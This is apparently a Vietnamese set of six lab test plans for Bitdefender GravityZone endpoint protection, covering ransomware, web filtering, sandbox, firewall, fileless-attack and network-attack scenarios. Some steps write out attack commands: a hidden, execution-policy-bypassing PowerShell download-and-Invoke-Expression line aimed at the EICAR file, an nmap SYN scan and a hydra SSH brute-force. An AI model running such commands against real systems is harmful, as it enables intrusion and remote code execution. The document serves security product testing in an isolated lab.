1. # **KỊCH BẢN: RANSOMWARE MITIGATION**

Tên kịch bản: Kiểm thử khả năng phát hiện, chặn và khôi phục ransomware trên Windows 10

Môi trường:

* Hệ điều hành: Windows 10 (VM)  
* Có kết nối Internet  
* Agent: Bitdefender Endpoint Security Tools (cài full modules)  
* Policy: Đầy đủ (Antimalware, HyperDetect, Advanced Threat Control, Ransomware Mitigation, Fileless Attack Protection…)

## **1\. Mục tiêu kiểm thử**

* Xác minh agent phát hiện hành vi mã hóa file của ransomware.  
* Xác minh khả năng chặn quá trình mã hóa.  
* Xác minh tính năng Ransomware Mitigation có tự động khôi phục file bị mã hóa hay không.  
* Kiểm tra alert/incident xuất hiện trên GravityZone Control Center.

## **2\. Điều kiện tiên quyết (Preconditions)**

* Agent đã được cài đặt đầy đủ và trạng thái Protected.  
* Policy đã bật:  
  * Antimalware → On-Access \+ On-Execute  
  * HyperDetect  
  * Advanced Threat Control (ATC)  
  * Ransomware Mitigation  
* Tạo thư mục test: C:\\RansomTest\\ và bỏ vào khoảng 20 \- 30 file (docx, xlsx, pdf, jpg, txt…).  
* Tắt Windows Defender (nếu còn) để tránh xung đột.  
* Ghi nhận hash của một số file quan trọng trước khi test.

## **3\. Các bước thực hiện**

### **Bước 1: Kiểm tra trạng thái ban đầu**

* Vào GravityZone → Network → chọn máy test → xem trạng thái agent và policy.  
* Chạy Full Scan một lần để đảm bảo máy sạch.

### **Bước 2: Thực hiện tấn công ransomware**

* Sử dụng sample ransomware đã được phân tích (ví dụ WannaCry biến thể đã disable, hoặc mẫu từ MalwareBazaar) trong môi trường cô lập.  
* Thực thi sample và để nó mã hóa thư mục test.

**Bước 3: Quan sát phản ứng của agent**

* Quan sát popup trên máy endpoint (nếu có).  
* Kiểm tra Process bị kill / file bị đưa vào Quarantine.  
* Kiểm tra thư mục C:\\RansomTest\\ xem file có bị mã hóa không, và có được khôi phục không.

**Bước 4: Kiểm tra trên GravityZone Console**

* Vào **Incidents** hoặc **Reports** → tìm sự kiện ransomware.  
* Kiểm tra chi tiết: Process name, file bị ảnh hưởng, hành động đã thực hiện (Block / Quarantine / Restore).  
* Xem Timeline / Attack visualization (nếu có).

**Bước 5: Kiểm tra khả năng khôi phục**

* Nếu Ransomware Mitigation hoạt động → file trong C:\\RansomTest\\ phải được khôi phục về trạng thái ban đầu.  
* So sánh hash file trước và sau.

## **4\. Kết quả mong đợi (Expected Result)**

* Phát hiện hành vi mã hóa  
* Process bị terminate  
* Files ít hoặc không bị mã hóa  
* File được khôi phục tự động  
* Có Incident / Alert xuất hiện  
* Ảnh hưởng hệ thống: CPU/RAM tăng tạm thời, không crash

## **5\. Ghi chú & Evidence cần thu thập**

* Screenshot popup trên endpoint  
* Screenshot Incident trên GravityZone  
* Danh sách file trước/sau khi test  
* Log từ agent (nếu cần)  
* Thời gian từ lúc thực thi đến lúc bị chặn

2. # **KỊCH BẢN: Bảo vệ web: Anti-phishing, Web Threat Protection, Web Access Control** 

Tên kịch bản: Kiểm thử khả năng phát hiện, ngăn chặn lừa đảo (Anti-phishing), mối đe dọa web (Web Threat Protection) và kiểm soát truy cập trang web (Web Access Control/Content Control ) trên Windows 10

Môi trường:

* Hệ điều hành: Windows 10 (VM)  
* Có kết nối Internet  
* Agent: Bitdefender Endpoint Security Tools (cài full modules)  
* Policy: kích hoạt đầy đủ các tính năng web protection  
  * Anti-Phishing (Bật Scan HTTP/HTTPS, chặn Phishing & Fraud)  
  * Web Threat Protection (Bật Scan HTTP/HTTPS, Search Advisor)  
  * Web Access Control (Thêm quy tắc cấm danh mục *Gambling*, *Adult*, *Games* hoặc chặn URL cụ thể) 

## **1\. Mục tiêu kiểm thử**

* Xác minh agent phát hiện Web Access Control (Thêm quy tắc cấm danh mục *Gambling*, *Adult*, *Games* hoặc chặn URL cụ thể)  
* Xác minh tính năng Web Access Control thực thi đúng chính sách cấm/cảnh báo khi người dùng truy cập các danh mục website bị giới hạn.  
* Kiểm tra việc hiển thị màn hình chặn (Block Page) trên trình duyệt mạng của máy endpoint.  
* Kiểm tra cảnh báo và ghi nhận nhật ký (Alert/Incident/Report) trên GravityZone Control Center .

## **2\. Điều kiện tiên quyết (Preconditions)**

* Agent đã được cài đặt đầy đủ và trạng thái Protected.  
* Policy: bảo vệ web đã được áp dụng xuống máy test Windows 10   
* Tắt các tiện ích mở rộng (extension) chặn quảng cáo hoặc chặn web thứ ba trên trình duyệt để tránh can thiệp kết quả .  
* Chứng thư số (SSL/TLS Certificate) của Bitdefender đã cài vào trình duyệt/hệ thống để đảm bảo quét được lưu lượng HTTPS mà không báo lỗi chứng chỉ .

## **3\. Các bước thực hiện**

### **Bước 1: Kiểm tra trạng thái ban đầu**

* Vào GravityZone → Network → chọn máy win 10 để test → kiểm tra trạng thái policy đã áp dụng đủ module **Network Protection (Web Threat, Anti-Phishing, Web Access Control**.  
* Mở trình duyệt (Chrome/Edge/Firefox) trên máy test để xác nhận kết nối mạng bình thường .

### **Bước 2: Thực hiện kiểm thử Anti-Phishing & Web Threat Protection** 

* Nhập và truy cập vào đường dẫn URL lừa đảo mẫu (Anti-Phishing Test URL).  
* Nhập và truy cập vào đường dẫn URL chứa mã độc mẫu (Web Threat Test URL).   
* Thử ấn tải một tập tin chứa mã độc thử nghiệm trực tiếp qua HTTP/HTTPS. 

### **Bước 3: Thực hiện kiểm thử Web Access Control** 

* Nhập và truy cập vào đường dẫn thuộc danh mục đã bị cấm trong Policy (ví dụ: trang web cá cược, trang game online...).  
* Kiểm tra việc truy cập vào danh mục cấm trong các khung giờ khác nhau (nếu áp dụng chính sách theo thời gian).

**Bước 4: Quan sát phản ứng của agent**

* Quan sát xem trình duyệt có lập tức bị chặn và chuyển hướng sang trang báo lỗi/báo chặn của Bitdefender hay không.  
* Xác minh lý do bị chặn hiển thị trên màn hình (Malicious Site, Phishing Site, hoặc Category Blocked).  
* Xác minh luồng tải file độc hại bị hủy bỏ ngay cấp độ mạng (Network level).

**Bước 5: Kiểm tra trên GravityZone Console**

* Truy cập phân hệ **Incidents** hoặc **Reports** → **Security Events / Web Threat** .  
* Tìm kiếm sự kiện liên quan đến máy test Windows 10\.   
* Kiểm tra thông tin chi tiết: URL bị chặn, IP/Domain, Loại đe dọa (Phishing / Web Threat / Content Control), Trình duyệt và User thực hiện. 

## **4\. Kết quả mong đợi (Expected Result)**

* Trình duyệt bị ngăn chặn tức thì khi truy cập vào trang Phishing hoặc trang độc hại; hiển thị trang cảnh báo của Bitdefender.  
* Web Access Control chặn thành công các trang web thuộc danh mục cấm theo đúng policy cấu hình.  
* Tiến trình tải tập tin độc hại qua web bị ngắt kết nối hoàn toàn trước khi file kịp lưu trữ xuống ổ đĩa.  
* Nhật ký sự kiện hiển thị đầy đủ, chính xác thông tin URL và loại đe dọa trên GravityZone Console.  
* Ảnh hưởng hệ thống: CPU/RAM tăng nhẹ không đáng kể khi giải mã HTTPS, không gây crash trình duyệt.

## **5\. Ghi chú & Evidence cần thu thập**

* Screenshot màn hình chặn của Bitdefender trên trình duyệt (cho từng trường hợp: Anti-Phishing, Web Threat, Web Access Control).  
* Screenshot nhật ký sự kiện/Incident trên giao diện GravityZone Control Center.  
* Danh sách chi tiết các URL mẫu đã sử dụng trong bài test.  
* Thời gian phản hồi từ lúc nhấn Enter truy cập URL đến khi xuất hiện màn hình chặn.

3. # **KỊCH BẢN ĐẶC BIỆT: Cloud Sandbox Analyzer** 

Tên kịch bản: Kiểm thử khả năng trích xuất, tải lên và phân tích chuyên sâu các tập tin đáng nghi qua Cloud Sandbox Analyzer trên Windows 10 và GravityZone Console.

Môi trường:

* Hệ điều hành: Windows 10 (VM)  
* Có kết nối Internet  
* Agent: Bitdefender Endpoint Security Tools (cài full modules)  
* Policy: đã kích hoạt tính năng Sandbox Analyzer:  
  * Mode: Automatic Submission (hoặc On-Execution Submission)  
  * Cấu hình hành động mặc định khi phát hiện tập tin nghi ngờ (Block/Quarantine hoặc Deny execution cho đến khi có kết quả).

## **1\. Mục tiêu kiểm thử**

* Xác minh Agent tự động phát hiện và gửi (submit) các tập tin thực thi lạ/chưa rõ nguồn gốc lên Cloud Sandbox Analyzer.  
* Xác minh cơ chế chặn/hoãn thi hành tập tin đáng nghi trong khi chờ kết quả phân tích từ Cloud Sandbox.   
* Kiểm tra chi tiết báo cáo Sandbox Report (Threat Score, sơ đồ hành vi, quy trình thực thi, MITRE ATT\&CK mapping) gửi về GravityZone Console.  
* Xác minh hành động tự động xử lý của hệ thống dựa trên đánh giá rủi ro từ Sandbox (Clean → cho phép chạy; Malicious → cách ly/xóa).

## **2\. Điều kiện tiên quyết (Preconditions)**

* Agent đã được cài đặt đầy đủ, ở trạng thái Protected và kết nối thông suốt tới Bitdefender Cloud.  
* Policy đã bật Sandbox Analyzer.  
* Tránh dùng file đã có sẵn Hash/Signature nổi tiếng.  
* Kích thước tệp test (File Size Limit) nên chọn các tệp mẫu test nhẹ (dưới 10 MB) để quá trình đẩy mẫu (upload) diễn ra nhanh chóng.   
* Chuẩn bị danh sách tập tin test:   
  * Tập tin thực thi mới/lạ chưa có trong CSDL signature thông thường (sử dụng mẫu malware test không nguy hại hoặc tự biên dịch file `.exe` / tài liệu đính kèm Macro .docm, .xlsm thử nghiệm).  
  * Tập tin EICAR hoặc mẫu mã độc test đã qua nén/đổi tên để tránh bị chặn ngay từ signature ban đầu. 

## **3\. Các bước thực hiện**

### **Bước 1: Kiểm tra trạng thái ban đầu**

* Trên GravityZone Console: Truy cập **Sandbox Analyzer** → kiểm tra cấu hình thiết lập (Submit files automatically, Action configuration).   
* Trên máy test Windows 10: Xác nhận dịch vụ Bitdefender Agent đang hoạt động bình thường.

### **Bước 2: Kích hoạt gửi mẫu lên Cloud Sandbox Analyzer** 

* **Cách 1 (Automatic / On-Execution):** Chép tập tin mẫu thử nghiệm từ USB/Internet vào máy test và tiến hành nhấp đúp để thực thi file.  
* **Cách 2 (Manual Submission \- từ Console):** Truy cập giao diện quản trị GravityZone → chọn mục Sandbox Analyzer → Tải trực tiếp (Manual Upload) tập tin đáng nghi lên Sandbox để phân tích thủ công.

**Bước 3: Quan sát phản ứng của agent**

* Quan sát thông báo từ Bitdefender Agent trên máy trạm (thông báo file đang được gửi đi phân tích tích cực trong môi trường Sandbox).   
* Kiểm tra xem tập tin có bị tạm dừng khởi chạy (Deny Execution / Sandbox Pending) trong khoảng thời gian phân tích hay không.

**Bước 4: Kiểm tra trên GravityZone Console**

* Vào phân hệ **Sandbox Analyzer** → **Analysis Decisions / Reports**.  
* Chọn tập tin vừa gửi để mở chi tiết báo cáo phân tích **Sandbox Report**.  
* Kiểm tra các chỉ số chuyên sâu:  
  * **Threat Score** (Điểm số đe dọa từ 0 \- 100).  
  * **Verdict** (Clean / Suspicious / Malicious).  
  * **Behavior Graph** (Cây tiến trình, thao tác ghi Registry, kết nối mạng C2).   
  * **MITRE ATT\&CK Framework Mapping**.

**Bước 5: Kiểm tra hành động xử lý sau phân tích**

* Nếu Sandbox kết luận tập tin là **Malicious**: Xác minh xem Agent trên máy Windows 10 có tự động chặn/xóa/đưa file vào Quarantine hay không.  
* Nếu Sandbox kết luận tập tin là **Clean**: Xác minh tập tin có được giải phóng và cho phép khởi chạy bình thường hay không.

## **4\. Kết quả mong đợi (Expected Result)**

* Tập tin nghi ngờ được Agent trích xuất và đẩy lên Cloud Sandbox Analyzer thành công.  
* Trong thời gian chờ kết quả, tiến trình đáng nghi bị ngăn chặn thực thi trên hệ thống Windows 10 để đảm bảo an toàn.  
* GravityZone Console trả về kết quả báo cáo Sandbox chi tiết với đầy đủ Threat Score, biểu đồ hành vi và liên kết kỹ thuật chi tiết.  
* Xử lý đúng hành động thiết lập: Xóa/cách ly file độc hại ngay khi nhận kết quả từ Sandbox.  
* Ảnh hưởng hệ thống: Không gây treo máy endpoint, quá trình tải mẫu diễn ra ngầm định không ảnh hưởng lớn đến dung lượng băng thông.

## **5\. Ghi chú & Evidence cần thu thập**

* Screenshot thông báo hiển thị trên Endpoint khi file gửi đi Sandbox (nếu có).  
* Screenshot toàn bộ giao diện **Sandbox Analyzer Report** trên Console (gồm Threat Score, Behavioral Tree và MITRE ATT\&CK matrix).  
* Mã Hash (MD5 / SHA256) của tập tin được gửi test trước và sau khi đưa vào Sandbox.  
* Thời gian hoàn tất từ lúc gửi mẫu đến khi nhận được kết quả phân tích đầy đủ trên Console.

4. # **KỊCH BẢN: FIREWALL \- KIỂM SOÁT KẾT NỐI MẠNG (NETWORK PROTECTION)**

Tên kịch bản: Kiểm thử khả năng ngăn chặn các cuộc dò quét cổng (Port Scan) và Ping (ICMP) trái phép vào máy trạm Windows 10\. Môi trường:

* Hệ điều hành: Gồm 01 máy ảo Windows 10 (IP giả định: 192.168.1.10 \- máy nạn nhân) và 01 máy ảo/máy thật khác (IP giả định: 192.168.1.20 \- máy tấn công)  
* Mạng: Cả 2 máy nằm trong cùng một mạng LAN (kết nối Bridge hoặc NAT trên VMware).  
* Agent: Bitdefender Endpoint Security Tools (cài đặt đầy đủ các module).  
* Policy: Kích hoạt module Firewall và Network Attack Defense.

## **1\. Mục tiêu kiểm thử**

* Xác minh hệ thống Firewall của Bitdefender có thể thay thế hoàn toàn tường lửa mặc định của hệ điều hành.  
* Kiểm tra khả năng chặn các gói tin Ping (ICMP Echo Request) từ các máy lạ trong mạng.  
* Kiểm tra khả năng khóa kết nối đến một cổng dịch vụ cụ thể (Ví dụ: chặn truy cập Remote Desktop \- Port 3389).  
* Quan sát và phân tích log cảnh báo (alert) xuất hiện trên GravityZone Control Center.

## **2\. Điều kiện tiên quyết (Preconditions)**

* Máy ảo Windows 10 đã được cài đặt Agent BEST thành công và đang online trên Console.  
* Windows Defender Firewall mặc định của máy ảo Windows 10 phải được tắt hoàn toàn để tránh xung đột.  
* Trên GravityZone Console, quản trị viên đã tạo một chính sách (Policy) và thiết lập 2 quy tắc (Rules) trong mục Firewall:  
  * Rule 1: *Deny* (Từ chối) giao thức *ICMP* hướng *Inbound* (đầu vào).  
  * Rule 2: *Deny* (Từ chối) giao thức *TCP* cổng *3389* hướng *Inbound*.  
* Policy đã được gán (Assign) và báo trạng thái áp dụng thành công (Applied) xuống máy Windows 10\.

## **3\. Các bước thực hiện**

* Bước 1: Khởi động máy ảo Windows 10, mở công cụ Command Prompt gõ lệnh `ipconfig` để kiểm tra và xác nhận lại địa chỉ IP của máy (VD: 192.168.1.10).  
* Bước 2: Từ máy tính tấn công (máy số 2), mở Command Prompt hoặc Terminal.  
* Bước 3: Thực hiện kiểm thử Ping bằng cách gõ lệnh: `ping 192.168.1.10 -t` (ping liên tục). Quan sát kết quả hiển thị trên màn hình.  
* Bước 4: Thực hiện kiểm thử Port bằng cách gõ lệnh Telnet: `telnet 192.168.1.10 3389` (để cố gắng kết nối vào cổng Remote Desktop của máy Windows 10).  
* Bước 5: Đăng nhập vào GravityZone Console, truy cập mục **Reports** hoặc **Network Incidents** để kiểm tra hệ thống có ghi nhận sự kiện chặn gói tin hay không.

## **4\. Kết quả mong đợi**

* Tại Bước 3: Màn hình máy tấn công không nhận được phản hồi ping, liên tục báo lỗi `Request timed out` do gói tin ICMP đã bị Bitdefender loại bỏ.  
* Tại Bước 4: Lệnh telnet thất bại, báo lỗi `Could not open connection to the host, on port 3389: Connect failed`.  
* Dưới góc phải màn hình máy Windows 10, Bitdefender có thể hiện pop-up nhỏ thông báo vừa chặn một kết nối mạng không hợp lệ.  
* Trên Console ghi nhận chi tiết: Thời gian diễn ra sự kiện, IP nguồn (của máy tấn công), IP đích (Windows 10\) và hành động (Action) là "Blocked" bởi Firewall Rule.

## **5\. Ghi chú & Evidence cần thu thập**

* **Ghi chú:** Nếu không dùng Telnet, có thể dùng công cụ Nmap (lệnh `nmap -p 3389 192.168.1.10`) từ máy tấn công để kiểm tra, kết quả cổng 3389 phải báo trạng thái là `filtered` (bị tường lửa chặn).  
* **Evidence (Bằng chứng) cần chụp ảnh:**  
  * Ảnh 1: Màn hình CMD máy tấn công hiển thị lỗi Ping (Request timed out) và Telnet.  
  * Ảnh 2: Màn hình GravityZone Console hiển thị Policy đã cấu hình 2 Rule chặn tương ứng.  
  * Ảnh 3: Màn hình log sự kiện Firewall trên Console ghi nhận thành công IP của máy tấn công.

5. # **KỊCH BẢN: HYPERDETECT \- NGĂN CHẶN MÃ ĐỘC ZERO-DAY (FILELESS ATTACK)**

Tên kịch bản: Kiểm thử khả năng nhận diện và chặn đứng các cuộc tấn công không tệp (Fileless) sử dụng công nghệ Machine Learning. Môi trường:

* Hệ điều hành: 01 Máy ảo Windows 10 (VM).  
* Kết nối: Máy ảo phải có kết nối Internet để phân tích mẫu mã độc.  
* Agent: Bitdefender Endpoint Security Tools (đã update signature mới nhất).  
* Policy: Bật tính năng Tunable Machine Learning (HyperDetect), Fileless Attack Protection và Advanced Threat Control.

## **1\. Mục tiêu kiểm thử**

* Chứng minh sự ưu việt của tính năng HyperDetect (chỉ có trên bản Premium) so với Antivirus truyền thống.  
* Xác minh agent phát hiện được đoạn script độc hại cố gắng chạy trực tiếp trên bộ nhớ (RAM) mà không tạo ra bất kỳ file .exe nào trên ổ cứng.  
* Kiểm tra khả năng tự động ngắt tiến trình (Terminate Process) của ứng dụng hợp lệ bị lợi dụng (ở đây là PowerShell).  
* Đọc hiểu báo cáo phân tích chuỗi tấn công (Kill Chain) trên GravityZone Control Center.

## **2\. Điều kiện tiên quyết (Preconditions)**

* Máy ảo Windows 10 đã được cài Agent và nhận kết nối từ Console.  
* Trên Policy của GravityZone, module **HyperDetect** đang được bật. Tại mục *Targeted Attacks* và *Suspicious Network Traffic*, mức độ bảo vệ (Protection Level) phải được kéo lên mức **Aggressive** (Khắt khe) và hành động (Action) là **Block** (Ngăn chặn).  
* Người thử nghiệm đã chuẩn bị sẵn một đoạn mã PowerShell an toàn nhưng giả lập hành vi tải payload (như mã EICAR hoặc script kết nối máy chủ C\&C).

## **3\. Các bước thực hiện**

* Bước 1: Khởi động máy ảo Windows 10\. Click chuột phải vào nút Start, chọn **Windows PowerShell (Admin)** để mở PowerShell với quyền cao nhất.  
* Bước 2: Dán và chạy đoạn lệnh giả lập tải thực thi mã độc không tệp. Ví dụ sử dụng lệnh chuẩn sau để ép PowerShell gọi tiến trình độc hại vào RAM:`powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NoProfile -Command "Invoke-WebRequest -Uri '[http://secure.eicar.org/eicar.com.txt](http://secure.eicar.org/eicar.com.txt)' | Invoke-Expression"`  
* Bước 3: Quan sát phản ứng ngay lập tức của cửa sổ PowerShell và hệ thống.  
* Bước 4: Đăng nhập vào GravityZone Console, truy cập mục **Incidents \> Endpoint Security** để xem chi tiết sự kiện bảo mật vừa phát sinh.

## **4\. Kết quả mong đợi**

* Tại Bước 2 & 3: Lệnh PowerShell không thể thực thi thành công. Cửa sổ PowerShell sẽ báo lỗi màu đỏ (như `Access is denied` hoặc `Process stopped`), hoặc tiến trình PowerShell bị buộc đóng đột ngột.  
* Bitdefender BEST hiển thị cảnh báo đỏ góc phải màn hình: "Threat blocked" và ghi rõ module bắt được là HyperDetect / Fileless Attack.  
* Trên Console báo cáo một Incident cấp độ High/Critical. Mục **Root Cause Analysis (Kill Chain)** vẽ sơ đồ cây trực quan, hiển thị rõ tiến trình gốc là `powershell.exe` đã bị chặn khi cố gắng thực thi đoạn script bất thường trên bộ nhớ.

## **5\. Ghi chú & Evidence cần thu thập**

* **Ghi chú:** Kịch bản này kiểm tra khả năng bắt lỗi hành vi trên RAM, tuyệt đối không dùng phần mềm tắt Antivirus để tải các file .exe ransomware thật về chạy thử để tránh rủi ro hỏng môi trường.  
* **Evidence (Bằng chứng) cần chụp ảnh:**  
  * Ảnh 1: Màn hình cửa sổ PowerShell hiển thị lỗi đỏ khi bị Bitdefender ngắt giữa chừng lúc nhập lệnh.  
  * Ảnh 2: Pop-up thông báo chặn mã độc của giao diện Agent BEST trên Windows 10\.  
  * Ảnh 3: Giao diện sơ đồ chuỗi tấn công (Kill Chain) cực kỳ trực quan trên Console, cho thấy rõ luồng đi của script và icon hình khiên chặn lại tại nút PowerShell.

6. # **KỊCH BẢN: NETWORK ATTACK DEFENSE**

**Tên kịch bản:** Kiểm thử khả năng phát hiện và chặn tấn công mạng (dò quét cổng, brute-force) giữa các thiết bị trong lab

**Môi trường:**

* Hệ điều hành: Ubuntu Server (VM)  
* Agent: Bitdefender Endpoint Security Tools (BEST for Linux)  
* Policy: Antimalware, Advanced Threat Control, **Network Attack Defense**

### **1\. Mục tiêu kiểm thử**

* Xác minh Network Attack Defense phát hiện hành vi dò quét cổng (port scan) nhắm vào endpoint.  
* Xác minh phát hiện hành vi brute-force (dò mật khẩu) nhắm vào dịch vụ SSH/RDP.  
* Xác minh IP tấn công bị chặn tạm thời hoặc kết nối bị cắt.  
* Kiểm tra alert/incident xuất hiện trên GravityZone Control Center, so sánh khả năng phát hiện giữa Windows và Linux.

### **2\. Điều kiện tiên quyết (Preconditions)**

* Agent đã cài đầy đủ trên cả 3 máy, trạng thái **Protected**.  
* Policy đã bật:  
  * Network Attack Defense trên Ubuntu Server  
  * Mức độ cảnh báo (aggression level) của NAD đặt ở mức mặc định hoặc Aggressive để dễ quan sát khi test  
* Một máy thứ 2 đóng vai trò “kẻ tấn công”, cài sẵn `nmap` và `hydra` (hoặc công cụ tương đương), **chỉ trong mạng lab cô lập**.  
* Trên Ubuntu Server: dịch vụ SSH đang chạy (`sshd`), có `ufw` bật song song để đối chiếu.  
* Ghi nhận cấu hình firewall/NAD ban đầu, chụp snapshot cả 3 VM.

### **3\. Các bước thực hiện**

**Bước 1: Kiểm tra trạng thái ban đầu**

* Vào GravityZone → Network → chọn từng máy test → xác nhận trạng thái agent và policy đã *Applied*.  
* Xác nhận NAD đang bật trong mục Policy → Antimalware → Network Attack Defense (hoặc mục tương ứng theo giao diện console).

**Bước 2: Dò quét cổng (Port Scan)**

* Từ máy tấn công, chạy:

```
  nmap -sS -p 1-1000 <IP Ubuntu Server>
```

* Lặp lại với kiểu quét khác (`-sV`, `-A`) nếu lần đầu không bị phát hiện, để kiểm tra ngưỡng nhận diện của NAD.

**Bước 3: Brute-force vào dịch vụ**

* Nhắm vào SSH của Ubuntu Server:

```sh
hydra -l testuser -P wordlist.txt ssh://<IP Ubuntu Server>
```

**Bước 4: Quan sát phản ứng của agent**

* Trên endpoint: kiểm tra popup cảnh báo (nếu có), xem kết nối từ IP tấn công có bị cắt giữa chừng không.  
* Trên Ubuntu Server: đối chiếu với log `ufw` (`sudo tail -f /var/log/ufw.log`) để phân biệt rõ chặn do Bitdefender hay do `ufw`.

**Bước 5: Kiểm tra trên GravityZone Console**

* Vào **Incidents** hoặc **Reports → Network Attacks Blocked** → tìm sự kiện tương ứng với từng máy.  
* Kiểm tra chi tiết: loại tấn công (port scan/brute-force), IP nguồn, IP đích, hành động đã thực hiện (Block/Report only).

**Bước 6: Kiểm tra khả năng chặn IP**

* Sau khi bị phát hiện, thử chạy lại `nmap`/`hydra` từ cùng IP tấn công, xem có bị chặn tiếp không hay NAD chỉ ghi nhận một lần.  
* Đổi sang máy tấn công khác IP, kiểm tra xem có bị phát hiện lại từ đầu không.

### **4\. Kết quả mong đợi (Expected Result)**

* Phát hiện được hành vi quét cổng và/hoặc brute-force trên Ubuntu Server.  
* Có cảnh báo/sự kiện trên GravityZone Console cho từng máy, ghi rõ IP tấn công.  
* Kết nối brute-force bị gián đoạn hoặc chậm lại đáng kể so với không có NAD.  
* Trên Ubuntu, nếu NAD không chặn được ở tầng agent, `ufw` vẫn chặn được ở tầng hệ điều hành — kết quả này cần ghi nhận trung thực, không gộp chung là “Bitdefender chặn”.  
* Ảnh hưởng hệ thống: CPU tăng nhẹ trong lúc quét, không crash dịch vụ.

### **5\. Ghi chú & Evidence cần thu thập**

* Screenshot popup cảnh báo trên từng endpoint (nếu có).  
* Screenshot sự kiện Network Attack Defense trên GravityZone Console  
* Kết quả `nmap`/`hydra` trước và sau khi NAD/firewall được bật (ảnh chụp terminal).  
* Log `ufw` trên Ubuntu Server đối chiếu với log của Bitdefender.  
* Thời gian từ lúc bắt đầu quét/brute-force đến lúc xuất hiện cảnh báo, ghi riêng cho từng máy để so sánh.  
* Ghi chú rõ: kịch bản này chỉ thực hiện trong mạng lab cô lập, không nhắm vào IP hoặc hệ thống ngoài phạm vi kiểm thử.

